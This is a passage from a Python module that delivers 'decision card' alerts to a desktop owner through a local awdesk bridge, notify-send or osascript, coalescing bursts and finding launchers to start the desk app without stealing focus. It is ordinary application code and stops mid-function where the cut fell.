"""Get the owner's attention without stealing their keyboard.

A card in a store nobody looks at is the original problem with extra steps, so a
raise has to *push*. That push has three hard constraints, and each one has already
bitten this repo:

1. **It must not steal focus.** Spawning ``powershell.exe`` from Python allocates a
   console on the interactive desktop that takes focus and eats keystrokes for as
   long as it lives. This is quality-gate 1t (STW001) — and note that
   ``-WindowStyle Hidden`` does NOT fix it (STW002): the console is allocated
   before the shell can hide it, so it flashes every single time. The fix is the
   ``CREATE_NO_WINDOW`` creation flag, which prevents allocation outright.

2. **It must not block the agent.** Notification is fire-and-forget. A toast
   backend that hangs must cost the raising session nothing, so everything here is
   spawned detached with a timeout and failures are returned, never raised.

3. **It must coalesce.** Cards fire on every fork, so a naive
   one-notification-per-card turns into a storm that trains the owner to dismiss
   without reading — which is exactly the outcome this feature exists to
   prevent. Inside the quiet window a burst collapses into one "N decisions
   waiting" summary.

The Windows toast channel is REMOVED (2026-08-31, owner decision): card toasts
presented under the PowerShell app id ("{1AC14E77-...}\\WindowsPowerShell\\...")
and their clicks led nowhere — the launch URL had no registered handler
(DTOAST001, measured 2026-08-30). DTOAST001 asserts both twin copies stay free
of Windows toast code.

Desktop routing (owner ruling, 2026-12-22):
* Decisions route through ``awdesk`` (``127.0.0.1:47931`` / configured bridge
  and ``~/.aither/decisions/`` store), the Decisions inbox (waybar/desk/copilot),
  and compact non-focus-stealing desktop notifications (``notify-send`` on
  Linux) — NEVER auto-spawning giant legacy ``adk.decisions.popup`` Tk windows
  that hijack half the screen.
* Legacy ``adk.decisions.popup`` is strictly opt-in behind
  ``AITHER_DECISION_POPUP=1`` (or explicit ``--popup`` on ``adk decide ask``)
  for bare headless fallback only. Even when opted in, a ``.desk-only`` kill
  file, a live desk fairy claim (``"attention": "fairy"``), or quiet mode still
  suppresses the Tk popup.
"""

from __future__ import annotations

import json
import os
import shutil
import subprocess
import sys
import time
from dataclasses import dataclass
from pathlib import Path
from typing import Any, Callable, Optional

from adk.decisions.quiet import is_quiet, quiet_reason
from adk.decisions.render import human_age, render_summary
from adk.decisions.store import STATUS_OPEN, DecisionCard, DecisionStore, decisions_dir
from adk.decisions.triage import decisions_waiting

#: Within this many seconds of the last raise, a new card is folded into a single
#: summary rather than raising its own window.
QUIET_WINDOW_SECONDS = float(os.getenv("AITHER_DECISIONS_QUIET_SECONDS", "45"))

#: The desk's liveness heartbeat, inside the card store's own directory (respecting
#: ``AITHER_DECISIONS_DIR``). awdesk rewrites it every 20 s while it is running with
#: its card watcher up.
DESK_ALIVE_FILENAME = ".desk-alive"

#: A heartbeat older than this is a desk that died (or was killed) without clearing
#: its file, NOT a desk that is about to show the card. The desk beats every 20 s, so
#: this is more than four missed beats; the file must read as dead well before a
#: raise is lost, because the cost of guessing wrong is a card nobody sees.
DESK_ALIVE_STALE_SECONDS = 90.0

#: The heartbeat key the desk sets while one of its surfaces owns the owner's
#: attention, and the one value that surface may claim. Absent = no claim.
DESK_ATTENTION_KEY = "attention"
DESK_ATTENTION_FAIRY = "fairy"

#: The heartbeat is ``{"pid":…,"at":…}`` plus at most a claim; anything far larger
#: is not a heartbeat, and is not worth reading on the raise path.
_DESK_ALIVE_MAX_BYTES = 64 * 1024

#: The port the desk bridge falls back to when nobody persisted a pick.
DESK_BRIDGE_DEFAULT_PORT = 47931

#: Where awdesk's launcher persists the port it actually bound
#: (``%APPDATA%\\Desk\\bridge-port.txt``). Hyper-V/WSL reserved TCP ranges move, so a
#: pinned port can come up dead after a reboot; the launcher picks and persists one.
DESK_PORT_FILE = Path("Desk") / "bridge-port.txt"


def desk_bridge_port_file() -> Path:
    """The port file awdesk's launcher writes on THIS machine.

    Twin of the platform's ``desk_bridge.py`` -- copied, not imported: this module
    also ships inside the standalone ``awask`` package, which has no AitherOS tree.
    """
    appdata = os.environ.get("APPDATA") or os.environ.get("XDG_CONFIG_HOME")
    base = Path(appdata) if appdata else Path.home() / ".config"
    return base / DESK_PORT_FILE


def desk_bridge_port(default: int = DESK_BRIDGE_DEFAULT_PORT) -> int:
    """The persisted desk-bridge port, else ``default``. Never raises.

    A pinned 47931 was the whole failure on 2026-11-07: the bridge was listening on
    the picked 49031 while every raise knocked on the dead default and returned
    "desk bridge unreachable", so the owner's Inbox never came forward.
    """
    try:
        text = desk_bridge_port_file().read_text(encoding="ascii", errors="replace").strip()
        port = int(text)
        return port if 0 < port < 65536 else default
    except (OSError, ValueError):
        return default


def _bridge_answers(url: str, timeout: float = 0.3) -> bool:
    """Does a bridge answer ``GET /health`` right now? A closed desk is normal."""
    import urllib.request  # noqa: PLC0415 - only this resolver needs the network

    try:
        with urllib.request.urlopen(url + "/health", timeout=timeout) as resp:  # noqa: S310
            return 200 <= int(getattr(resp, "status", 200) or 0) < 300
    except Exception:  # noqa: BLE001 - refused, timeout and malformed all mean "no"
        return False


_bridge_url_cache: "tuple[float, str] | None" = None


def _env_desk_bridge_url() -> str:
    """``AWDESK_URL``; awsh hands ``AITHERSHELL_AWDESK_URL`` over as the EVENTS url."""
    explicit = (os.getenv("AWDESK_URL") or os.getenv("AITHERSHELL_AWDESK_URL") or "").strip()
    return explicit.rstrip("/").removesuffix("/events")


def desk_bridge_url(host: str = "127.0.0.1",
                    default: int = DESK_BRIDGE_DEFAULT_PORT,
                    *, probe: bool = True) -> str:
    """Where the live desk bridge answers, chosen by LIVENESS.

    Candidates in order: the env URL, the port awdesk's launcher persisted, the
    constant -- the first that answers ``GET /health`` within 300 ms. The FILE is a
    record, not proof: measured 2026-11-07 10:45 PT the running desk (relaunched
    without the Startup launcher) listened on 47931 while the file still said 49031,
    so reading the file alone fails in the opposite direction. Nothing answering
    means the desk is closed, which is normal; the file's port is then the answer.
    """
    global _bridge_url_cache
    persisted = f"http://{host}:{desk_bridge_port(default)}"
    if not probe:
        return _env_desk_bridge_url() or persisted
    now = time.monotonic()
    if _bridge_url_cache is not None and now - _bridge_url_cache[0] < 30.0:
        return _bridge_url_cache[1]
    candidates: list[str] = []
    explicit = _env_desk_bridge_url()
    if explicit:
        candidates.append(explicit)
    for port in (desk_bridge_port(default), default):
        url = f"http://{host}:{port}"
        if url not in candidates:
            candidates.append(url)
    chosen = next((url for url in candidates if _bridge_answers(url)), persisted)
    _bridge_url_cache = (now, chosen)
    return chosen


@dataclass
class NotifyResult:
    """What actually happened. Reported, never raised."""

    delivered: list[str]
    skipped: list[str]
    errors: list[str]

    @property
    def ok(self) -> bool:
        return bool(self.delivered)

    def describe(self) -> str:
        parts = []
        if self.delivered:
            parts.append("notified via " + ", ".join(self.delivered))
        if self.skipped:
            parts.append("skipped " + ", ".join(self.skipped))
        if self.errors:
            parts.append("errors: " + "; ".join(self.errors))
        return " · ".join(parts) or "no notification channels available"


def _state_file() -> Path:
    return decisions_dir() / ".notify-state.json"


def _read_state() -> dict:
    try:
        return json.loads(_state_file().read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return {}


def _write_state(data: dict) -> None:
    target = _state_file()
    tmp = target.with_suffix(f".{os.getpid()}.tmp")
    try:
        tmp.write_text(json.dumps(data), encoding="utf-8")
        os.replace(tmp, target)
    except OSError:
        # Losing the coalescing state costs one extra toast. It must never cost a
        # raise, so this is deliberately swallowed rather than propagated.
        return


# ── macOS / Linux ───────────────────────────────────────────────────────────────


def _macos_toast(title: str, body: str, **_: object) -> Optional[str]:
    script = (
        f'display notification "{body[:200]}" with title "{title[:100]}" '
        'sound name "Submarine"'
    )
    try:
        proc = subprocess.run(
            ["osascript", "-e", script],
            capture_output=True, text=True, timeout=20,
            encoding="utf-8", errors="replace",
        )
    except (FileNotFoundError, subprocess.TimeoutExpired) as exc:
        return f"osascript unavailable: {exc}"
    return None if proc.returncode == 0 else (proc.stderr or "").strip()[:300]


#: Canonical opt-in env var for the legacy Tk decision popup window.
#: Never auto-spawns on AitherOS/awdesk or desktops with notifications.
POPUP_OPT_IN_ENV = "AITHER_DECISION_POPUP"
#: Legacy plural spelling still honoured for explicit opt-in / opt-out.
LEGACY_POPUP_ENV = "AITHER_DECISIONS_POPUP"
_FALSY_ENV_VALUES = frozenset({"0", "false", "no", "off"})


def _linux_toast(title: str, body: str, *, urgency: str = "normal") -> Optional[str]:
    if os.environ.get("PYTEST_CURRENT_TEST") or os.environ.get("AITHER_NO_GUI_PROMPT"):
        return "desktop notification suppressed under test"
    # Keep "high" at normal urgency so Wayland notification daemons (mako/dunst)
    # auto-dismiss cleanly rather than pinning a sticky critical banner; reserve
    # critical urgency strictly for critical cards.
    level = {"critical": "critical", "low": "low"}.get(urgency, "normal")
    try:
        proc = subprocess.run(
            [
                "notify-send",
                "-u", level,
                "-a", "AitherOS Decisions",
                "-i", "dialog-question",
                title[:110],
                body[:280],
            ],
            capture_output=True, text=True, timeout=5,
            encoding="utf-8", errors="replace",
        )
    except (FileNotFoundError, OSError, subprocess.TimeoutExpired) as exc:
        return f"notify-send unavailable: {exc}"
    return None if proc.returncode == 0 else (proc.stderr or "").strip()[:300]


def desktop_notifications_available() -> bool:
    """True when a compact, non-focus-stealing desktop notification channel exists.

    Windows stays excluded (DTOAST001: Windows toast channel removed 2026-08-31).
    On Linux, requires ``notify-send`` plus an active graphical/D-Bus session.
    """
    if sys.platform.startswith("win"):
        return False
    if sys.platform == "darwin":
        return bool(shutil.which("osascript"))
    if not shutil.which("notify-send"):
        return False
    return bool(
        os.getenv("DISPLAY")
        or os.getenv("WAYLAND_DISPLAY")
        or os.getenv("DBUS_SESSION_BUS_ADDRESS")
    )


def native_toast(title: str, body: str, *, urgency: str = "normal") -> Optional[str]:
    """Platform-appropriate native notification. Returns an error string or None.

    Windows is REMOVED from this channel (2026-08-31, owner decision) — DTOAST001
    asserts the twin copies stay free of Windows toast code. On Linux, compact
    ``notify-send`` notifications are enabled by default when a desktop session
    is available so decisions never hijack the screen with a Tk popup.
    """
    if sys.platform.startswith("win"):
        return "windows toast channel removed 2026-08-31 (owner decision)"
    if not toast_enabled():
        return "disabled or desktop notifications unavailable"
    # Quiet (Do-not-disturb, or a full-screen app): the card stays in the store
    # and the badge; only the interruption is held.
    quiet, why = is_quiet()
    if quiet:
        return f"held while quiet: {why}"
    if sys.platform == "darwin":
        return _macos_toast(title, body)
    return _linux_toast(title, body, urgency=urgency)


def toast_enabled() -> bool:
    """Compact desktop notifications (Linux ``notify-send`` on by default).

    Windows is excluded outright since 2026-08-31 (DTOAST001). Set
    ``AITHER_DECISIONS_TOAST=0`` to disable explicitly, or ``=1`` to opt in on
    macOS.
    """
    if sys.platform.startswith("win"):
        return False
    flag = os.getenv("AITHER_DECISIONS_TOAST", "").strip().lower()
    if flag in _FALSY_ENV_VALUES:
        return False
    if flag in ("1", "true", "yes", "on"):
        return True
    if sys.platform == "darwin":
        return False
    return desktop_notifications_available()


def popup_opted_in(*, explicit: bool = False, env: Optional[dict] = None) -> bool:
    """True ONLY when the caller explicitly opted into legacy ``adk.decisions.popup``.

    Opt-in sources:
    * ``explicit=True`` (CLI ``--popup`` flag)
    * ``AITHER_DECISION_POPUP=1`` (canonical)
    * ``AITHER_DECISIONS_POPUP=1`` (legacy plural spelling)

    When unset, returns ``False`` — legacy Tk popups NEVER auto-spawn.
    """
    if explicit:
        return True
    env_map = os.environ if env is None else env
    primary = (env_map.get(POPUP_OPT_IN_ENV) or "").strip().lower()
    if primary:
        return primary in _TRUTHY_ENV_VALUES
    legacy = (env_map.get(LEGACY_POPUP_ENV) or "").strip().lower()
    if legacy:
        return legacy in _TRUTHY_ENV_VALUES
    return False


def popup_enabled(*, explicit: bool = False) -> bool:
    """Whether the legacy Tk card window is allowed to spawn.

    Strictly opt-in (owner ruling 2026-12-22): requires ``explicit=True``
    (``--popup``) or ``AITHER_DECISION_POPUP=1`` (or legacy
    ``AITHER_DECISIONS_POPUP=1``), AND honours quiet mode, ``.popup-off``
    kill-switch, and graphical display availability on Linux.
    """
    if not explicit:
        primary = os.getenv(POPUP_OPT_IN_ENV, "").strip().lower()
        legacy = os.getenv(LEGACY_POPUP_ENV, "").strip().lower()
        if primary in _FALSY_ENV_VALUES or (not primary and legacy in _FALSY_ENV_VALUES):
            return False
    if not popup_opted_in(explicit=explicit):
        return False
    if is_quiet()[0]:
        return False
    if not explicit:
        try:
            if (Path.home() / ".aither" / "decisions" / ".popup-off").is_file():
                return False
        except OSError:
            return False
    if not sys.platform.startswith("win") and sys.platform != "darwin":
        # An X-less Linux box would raise a window nobody can see.
        return bool(os.getenv("DISPLAY") or os.getenv("WAYLAND_DISPLAY"))
    return True


def _bridge_probe_allowed(store_dir: Optional[Path] = None) -> bool:
    """Whether probing the live local awdesk HTTP bridge is appropriate here.

    In pytest runs, never accidentally detect the host desktop's live ``awdesk``
    on ``:47931`` unless an explicit ``AWDESK_URL`` / ``AITHERSHELL_AWDESK_URL``
    was configured for the test. Similarly, a scratch ``store_dir`` outside the
    default ``~/.aither/decisions`` is not watched by the default host desk.
    """
    if _env_desk_bridge_url():
        return True
    if os.environ.get("PYTEST_CURRENT_TEST") or os.environ.get("AITHER_NO_GUI_PROMPT"):
        return False
    if store_dir is not None:
        try:
            default_dir = (Path.home() / ".aither" / "decisions").resolve()
            if Path(store_dir).resolve() != default_dir:
                return False
        except OSError:
            return False
    return True


def desk_bridge_alive(store_dir: Optional[Path] = None, *, timeout: float = 0.3) -> bool:
    """Is the ``awdesk`` loopback HTTP bridge (``:47931`` / ``AWDESK_URL``) healthy?"""
    if not _bridge_probe_allowed(store_dir):
        return False
    candidates: list[str] = []
    explicit = _env_desk_bridge_url()
    if explicit:
        candidates.append(explicit)
    for port in (desk_bridge_port(DESK_BRIDGE_DEFAULT_PORT), DESK_BRIDGE_DEFAULT_PORT):
        url = f"http://127.0.0.1:{port}"
        if url not in candidates:
            candidates.append(url)
    return any(_bridge_answers(url, timeout=timeout) for url in candidates)


def notify_desk_bridge(card: DecisionCard, *, store_dir: Optional[Path] = None,
                       timeout: float = 0.6) -> Optional[str]:
    """Refresh ``awdesk``'s decision queue over its live HTTP bridge without stealing focus.

    ``awdesk`` watches ``~/.aither/decisions/`` via ``fs.watch`` and serves the
    live queue on ``GET /decisions`` (default ``http://127.0.0.1:47931/decisions``).
    Calling ``GET /decisions`` forces an immediate queue read without raising
    the Console window or stealing keyboard focus. Returns ``None`` on HTTP 2xx,
    else a short reason string. Never raises.
    """
    import urllib.error
    import urllib.request

    if not _bridge_probe_allowed(store_dir):
        return "bridge probe skipped (non-default store or test)"
    base = desk_bridge_url(probe=True)
    req = urllib.request.Request(f"{base}/decisions", method="GET")
    req.add_header("Accept", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:  # noqa: S310
            status = int(getattr(resp, "status", 200) or 0)
            if 200 <= status < 300:
                return None
            return f"desk bridge HTTP {status}"
    except (urllib.error.URLError, OSError, ValueError) as exc:
        return f"desk bridge unreachable: {exc}"


def desk_alive(store_dir: Optional[Path] = None) -> bool:
    """Is awdesk running on THIS card store (fresh ``.desk-alive`` OR healthy HTTP bridge)?

    Checks the fast ``<store>/.desk-alive`` heartbeat file first (written every
    20 s by awdesk's ``decision-cards.cjs``), then falls back to probing the
    configured ``awdesk`` HTTP bridge (``GET /health`` on ``127.0.0.1:47931`` /
    ``AWDESK_URL``) so a live desk is detected even before its first heartbeat.
    """
    try:
        beat = (Path(store_dir) if store_dir is not None else decisions_dir())
        age = time.time() - (beat / DESK_ALIVE_FILENAME).stat().st_mtime
        if age < DESK_ALIVE_STALE_SECONDS:
            return True
    except OSError:
        pass
    return desk_bridge_alive(store_dir=store_dir)


def desk_attention_claim(store_dir: Optional[Path] = None) -> str:
    """The surface the desk says owns the owner's attention right now, or ``""``.

    awdesk adds ``"attention": "fairy"`` to its ``.desk-alive`` heartbeat ONLY while
    the fairy is visible and running its nudge/escalation engine; the key is absent
    otherwise. While that claim is live, a raised card is already in front of the
    owner (owner, 2026-11-08: these cards "need to live in the fairy"), so
    :func:`notify` does not spawn the Tk window beside it.

    The claim is only as good as the heartbeat that carries it, so it is judged by
    the SAME staleness rule as :func:`desk_alive`: a desk that died with the fairy
    up leaves the claim in a file nobody is refreshing. Every failure falls toward
    the window — a stale, absent, unreadable, oversized, non-JSON or non-object
    heartbeat, or a non-string value, all return ``""``.

    Args:
        store_dir: the card store directory; defaults to :func:`decisions_dir`.

    Returns:
        The claimed surface name (e.g. ``"fairy"``), stripped, or ``""`` for no
        live claim. Never raises.
    """
    try:
        beat = (Path(store_dir) if store_dir is not None else decisions_dir())
        path = beat / DESK_ALIVE_FILENAME
        if time.time() - path.stat().st_mtime >= DESK_ALIVE_STALE_SECONDS:
            return ""
        with path.open("rb") as handle:
            raw = handle.read(_DESK_ALIVE_MAX_BYTES + 1)
    except OSError:
        return ""
    if len(raw) > _DESK_ALIVE_MAX_BYTES:
        return ""
    try:
        payload = json.loads(raw.decode("utf-8-sig"))
    except (UnicodeDecodeError, ValueError):
        return ""
    if not isinstance(payload, dict):
        return ""
    claim = payload.get(DESK_ATTENTION_KEY)
    return claim.strip() if isinstance(claim, str) else ""


# ── starting the desk: where a credential ask goes when the desk is down ───────
#
# Owner, 2026-10-28: credential intake goes through awdesk/awconnect, "not one-off
# Python scripts". The masked field lives in the desk Inbox (its CredentialRow pipes
# the value into the vault's stdin door), so a credential ask that finds the desk
# down STARTS it, the way this machine starts it at logon, and waits for its
# heartbeat. Nothing here opens any other window.

#: The command awsh already reads for "how do I start the desk" (an explicit override).
DESK_START_ENV = "AWDESK_START_CMD"

#: Seconds to wait for a desk this process started to write its first heartbeat
#: (the beat starts after the desk's card watcher, so it is not instant). Measured
#: 2026-10-28 on the owner's desktop: 15 s from the logon launcher to the first beat.
DESK_START_WAIT_SECONDS = float(os.getenv("AITHER_DESK_START_WAIT", "60"))

#: The desk's own login entries (awdesk linux-integration.cjs / macos-integration.cjs).
_LINUX_DESKTOP_ID = "aither-desk.desktop"
_MAC_AGENT_LABEL = "com.aitherium.desk"

#: Opt-in AitherOS Shell Next (apps/shell-next) companion controls.
#: Default remains apps/desk (awdesk) unless the operator explicitly opts in.
SHELL_COMPANION_ENV = "AITHER_DESKTOP_COMPANION"
SHELL_NEXT_OPT_IN_ENV = "AITHER_USE_SHELL_NEXT"
SHELL_NEXT_START_ENV = "AITHER_SHELL_START_CMD"
_SHELL_NEXT_LINUX_DESKTOP_ID = "aitheros-shell.desktop"
_SHELL_NEXT_MAC_AGENT_LABEL = "com.aitherium.shell-next"
_SHELL_NEXT_COMPANION_VALUES = frozenset({"aitheros-shell", "shell-next"})
_TRUTHY_ENV_VALUES = frozenset({"1", "true", "yes", "on"})

#: CREATE_NO_WINDOW alone, never with DETACHED_PROCESS: a console launcher gets a
#: console with NO window, and the console programs IT runs inherit that hidden console
#: instead of each being handed a new, visible one (a detached parent has none to give).
_LAUNCHER_FLAGS = 0x08000000


@dataclass
class DeskLauncher:
    """How this machine starts awdesk: the argv, and one line naming it."""

    argv: list[str]
    how: str



def desk_only() -> bool:
    """True when ``~/.aither/decisions/.desk-only`` exists: a live desk is the ONLY
    surface and the card window is not spawned beside it (the pre-2026-11-07 rule).

    It shipped first as a hand edit in the GENERATED ``awask`` copy -- a file whose own
    header says "regenerate instead, or the next run pays you back by reverting it" -- so
    the rule lives here now, where the generator reads it from.
    """
    try:
        return (Path.home() / ".aither" / "decisions" / ".desk-only").is_file()
    except OSError:
        return False

def _split_command(cmd: str, *, windows: bool) -> list[str]:
    import shlex

    # posix=False on Windows: POSIX mode reads a backslash as an escape and mangles
    # every path. It keeps the quotes on a quoted argument instead, so strip them.
    parts = shlex.split(cmd, posix=not windows)
    return [p[1:-1] if len(p) > 1 and p[0] == p[-1] and p[0] in "\"'" else p
            for p in parts]


def _desktop_entry_argv(path: Path) -> Optional[list[str]]:
    """The ``Exec=`` argv of a freedesktop entry, its ``%U``-style field codes dropped."""
    try:
        text = path.read_text(encoding="utf-8")
    except OSError:
        return None
    for line in text.splitlines():
        if line.startswith("Exec="):
            argv = [a for a in _split_command(line[len("Exec="):], windows=False)
                    if not (len(a) == 2 and a.startswith("%"))]
            return argv or None
    return None


def shell_next_opted_in(env: Optional[dict] = None) -> bool:
    """True only when the operator explicitly opted into ``aitheros-shell`` (apps/shell-next).

    ``apps/desk`` (awdesk) remains the default companion unless
    ``AITHER_DESKTOP_COMPANION=aitheros-shell`` (or ``shell-next``) or a truthy
    ``AITHER_USE_SHELL_NEXT`` is set.
    """
    env = os.environ if env is None else env
    companion = (env.get(SHELL_COMPANION_ENV) or "").strip().lower()
    if companion in _SHELL_NEXT_COMPANION_VALUES:
        return True
    if companion in ("desk", "awdesk", "apps/desk"):
        return False
    flag = (env.get(SHELL_NEXT_OPT_IN_ENV) or "").strip().lower()
    return flag in _TRUTHY_ENV_VALUES


def shell_next_launcher(
    env: Optional[dict] = None,
    home: Optional[Path] = None,
    platform: Optional[str] = None,
    which: Optional[Callable[[str], Optional[str]]] = None,
) -> Optional[DeskLauncher]:
    """Locate the opt-in ``aitheros-shell`` (apps/shell-next) companion launcher, or None."""
    env = os.environ if env is None else env
    plat = platform or sys.platform
    home = Path(home) if home is not None else Path.home()
    windows = plat.startswith("win")
    which_fn = shutil.which if which is None else which

    explicit = (env.get(SHELL_NEXT_START_ENV) or "").strip()
    if explicit:
        argv = _split_command(explicit, windows=windows)
        return DeskLauncher(argv, f"{SHELL_NEXT_START_ENV} command") if argv else None

    if windows:
        appdata = (env.get("APPDATA") or "").strip()
        startup = (Path(appdata) / "Microsoft" / "Windows" / "Start Menu" / "Programs"
                   / "Startup") if appdata else None
        shims = sorted(startup.glob("*aitheros-shell*.vbs")) if startup and startup.is_dir() else []
        if shims:
            system_root = (env.get("SystemRoot") or env.get("SYSTEMROOT") or r"C:\Windows")
            cscript = str(Path(system_root) / "System32" / "cscript.exe")
            return DeskLauncher([cscript, "//B", "//Nologo", str(shims[0])],
                                f"aitheros-shell logon launcher {shims[0].name}")
        candidates: list[Path] = []
        local_app = (env.get("LOCALAPPDATA") or "").strip()
        if local_app:
            base = Path(local_app)
            candidates.extend([
                base / "AitherOS" / "shell-next" / "aitheros-shell.exe",
                base / "AitherOS" / "aitheros-shell.exe",
                base / "Programs" / "aitheros-shell" / "aitheros-shell.exe",
            ])
        user_profile = (env.get("USERPROFILE") or "").strip()
        profile_root = Path(user_profile) if user_profile else home
        candidates.append(profile_root / ".aither" / "bin" / "aitheros-shell.exe")
        for cand in candidates:
            if cand.is_file():
                return DeskLauncher([str(cand)], f"aitheros-shell binary {cand.name}")
        found_bin = which_fn("aitheros-shell.exe") or which_fn("aitheros-shell")
        if found_bin:
            return DeskLauncher([found_bin], "aitheros-shell on PATH")
        return None

    if plat == "darwin":
        agent = home / "Library" / "LaunchAgents" / f"{_SHELL_NEXT_MAC_AGENT_LABEL}.plist"
        if agent.is_file() and hasattr(os, "getuid"):
            return DeskLauncher(["launchctl", "kickstart",
                                 f"gui/{os.getuid()}/{_SHELL_NEXT_MAC_AGENT_LABEL}"],
                                f"aitheros-shell LaunchAgent {_SHELL_NEXT_MAC_AGENT_LABEL}")
        for cand in (home / ".aither" / "bin" / "aitheros-shell",):
            if cand.is_file():
                return DeskLauncher([str(cand)], f"aitheros-shell binary {cand.name}")
        found_bin = which_fn("aitheros-shell")
        return DeskLauncher([found_bin], "aitheros-shell on PATH") if found_bin else None

    for entry in (home / ".config" / "autostart" / _SHELL_NEXT_LINUX_DESKTOP_ID,
                  home / ".local" / "share" / "applications" / _SHELL_NEXT_LINUX_DESKTOP_ID):
        argv = _desktop_entry_argv(entry) if entry.is_file() else None
        if argv:
            return DeskLauncher(argv, f"aitheros-shell desktop entry {entry.name}")
    for cand in (home / ".local" / "bin" / "awnix-shell-next",
                 home / ".local" / "bin" / "aitheros-shell",
                 home / ".aither" / "bin" / "aitheros-shell"):
        if cand.is_file():
            return DeskLauncher([str(cand)], f"aitheros-shell binary {cand.name}")
    found_bin = which_fn("aitheros-shell")
    return DeskLauncher([found_bin], "aitheros-shell on PATH") if found_bin else None


def _default_desk_launcher(
    env: dict,
    home: Path,
    plat: str,
    windows: bool,
) -> Optional[DeskLauncher]:
    if windows:
        appdata = (env.get("APPDATA") or "").strip()
        startup = (Path(appdata) / "Microsoft" / "Windows" / "Start Menu" / "Programs"
                   / "Startup") if appdata else None
        shims = sorted(startup.glob("*awdesk*.vbs")) if startup and startup.is_dir() else []
        if shims:
            system_root = (env.get("SystemRoot") or env.get("SYSTEMROOT") or r"C:\Windows")
            # cscript, not wscript. The shim runs a console program through
            # WScript.Shell.Exec (its netstat port check); under the windowless wscript
            # that child is handed a NEW console. Measured 2026-10-28, twice each:
            # wscript -> 1 new top-level window (OpenConsole.exe PseudoConsoleWindow);
            # cscript started with _LAUNCHER_FLAGS -> 0, the child shares its hidden
            # console. Same script, same exit codes; electron is GUI and attaches to none.
            cscript = str(Path(system_root) / "System32" / "cscript.exe")
            return DeskLauncher([cscript, "//B", "//Nologo", str(shims[0])],
                                f"logon launcher {shims[0].name}")
        try:
            from adk.desk_release import find_desk_exe, installed_desk_windows
        except ImportError:  # awask without awdk: only the launchers above exist
            return None
        exe = find_desk_exe(installed_desk_windows())
        return DeskLauncher([exe, "--background"], "installed Desk.exe") if exe else None
    if plat == "darwin":
        agent = home / "Library" / "LaunchAgents" / f"{_MAC_AGENT_LABEL}.plist"
        if agent.is_file() and hasattr(os, "getuid"):
            return DeskLauncher(["launchctl", "kickstart",
                                 f"gui/{os.getuid()}/{_MAC_AGENT_LABEL}"],
                                f"LaunchAgent {_MAC_AGENT_LABEL}")
        return None
    for entry in (home / ".config" / "autostart" / _LINUX_DESKTOP_ID,
                  home / ".local" / "share" / "applications" / _LINUX_DESKTOP_ID):
        argv = _desktop_entry_argv(entry) if entry.is_file() else None
        if argv:
            return DeskLauncher(argv, f"desktop entry {entry.name}")
    return None


def resolve_desktop_companion(
    env: Optional[dict] = None,
    home: Optional[Path] = None,
    platform: Optional[str] = None,
    which: Optional[Callable[[str], Optional[str]]] = None,
) -> dict[str, Any]:
    """Resolve the active desktop companion (default ``apps/desk``, opt-in ``aitheros-shell``)."""
    env_map = os.environ if env is None else env
    plat = platform or sys.platform
    home_dir = Path(home) if home is not None else Path.home()
    windows = plat.startswith("win")
    opted_in = shell_next_opted_in(env_map)

    explicit = (env_map.get(DESK_START_ENV) or "").strip()
    if explicit:
        argv = _split_command(explicit, windows=windows)
        launcher = DeskLauncher(argv, f"{DESK_START_ENV} command") if argv else None
        return {
            "companion": "desk",
            "source_subdir": "apps/desk",
            "opted_in": opted_in,
            "fallback_to_desk": False,
            "launcher": launcher,
        }

    if opted_in:
        shell_found = shell_next_launcher(
            env=env_map, home=home_dir, platform=plat, which=which
        )
        if shell_found is not None:
            return {
                "companion": "aitheros-shell",
                "source_subdir": "apps/shell-next",
                "opted_in": True,
                "fallback_to_desk": False,
                "launcher": shell_found,
            }
        desk_fallback = _default_desk_launcher(env_map, home_dir, plat, windows)
        return {
            "companion": "desk",
            "source_subdir": "apps/desk",
            "opted_in": True,
            "fallback_to_desk": desk_fallback is not None,
            "launcher": desk_fallback,
        }

    desk_found = _default_desk_launcher(env_map, home_dir, plat, windows)
    return {
        "companion": "desk",
        "source_subdir": "apps/desk",
        "opted_in": False,
        "fallback_to_desk": False,
        "launcher": desk_found,
    }


def desk_launcher(env: Optional[dict] = None, home: Optional[Path] = None,
                  platform: Optional[str] = None) -> Optional[DeskLauncher]:
    """How THIS machine normally starts its desktop companion, or None when not installed.

    Defaults to ``apps/desk`` (awdesk). In order: the explicit ``AWDESK_START_CMD``;
    when explicitly opted into ``aitheros-shell`` (``AITHER_DESKTOP_COMPANION=aitheros-shell``
    or ``AITHER_USE_SHELL_NEXT=1``), tries ``aitheros-shell`` first and falls back to
    ``apps/desk`` if not installed; on Windows the logon launcher in the Startup folder
    (``*awdesk*.vbs``, the same bytes that start it at every logon, run by cscript in a
    hidden console) and then the installed ``Desk.exe``; on macOS the desk's LaunchAgent;
    on Linux its autostart entry, then its menu entry. None is "not installed here",
    never a guessed path.
    """
    return resolve_desktop_companion(env=env, home=home, platform=platform)["launcher"]


def _spawn_detached(argv: list[str]) -> Optional[str]:
    """Run the launcher with no console window and no handle on it. An error, or None."""
    kwargs: dict = {"stdin": subprocess.DEVNULL, "stdout": subprocess.DEVNULL,
                    "stderr": subprocess.DEVNULL}
    if os.name == "nt":
        kwargs["creationflags"] = _LAUNCHER_FLAGS
    else:
        kwargs["start_new_session"] = True
    try:
        subprocess.Popen(argv, **kwargs)  # noqa: S603 - argv from desk_launcher, no shell
    except (OSError, ValueError) as exc:
        return f"{type(exc).__name__}: {exc}"
    return None


def start_desk(*, store_dir: Optional[Path] = None,
               launcher: Optional[DeskLauncher] = None,
               wait_s: Optional[float] = None,
               spawn=None, sleep=time.sleep, clock=time.monotonic) -> "tuple[bool, str]":
    """Start awdesk through its own launcher; ``(True, why)`` once its heartbeat is fresh.

    Never raises and never opens anything but the desk. ``(False, why)`` names the
    step that failed (not installed, the launcher would not run, no heartbeat in
    time), so the caller can move on to the remote surfaces and say why.
    """
    if desk_alive(store_dir):
        return True, "awdesk is running"
    found = launcher if launcher is not None else desk_launcher()
    if found is None:
        return False, "awdesk is not installed on this machine (no launcher found)"
    # 🚩 A TEST RUN MUST NEVER START THE OWNER'S DESK. Keyed on the marker pytest sets
    # for every test, so a new test file is safe without remembering to stub this;
    # a test that means to start one passes its own `spawn`.
    if spawn is None and (os.environ.get("PYTEST_CURRENT_TEST")
                          or os.environ.get("AITHER_NO_GUI_PROMPT")):
        return False, f"awdesk start suppressed under test (would run the {found.how})"
    error = (spawn or _spawn_detached)(list(found.argv))
    if error:
        return False, f"the {found.how} did not start ({error})"
    budget = DESK_START_WAIT_SECONDS if wait_s is None else float(wait_s)
    started = clock()
    while True:
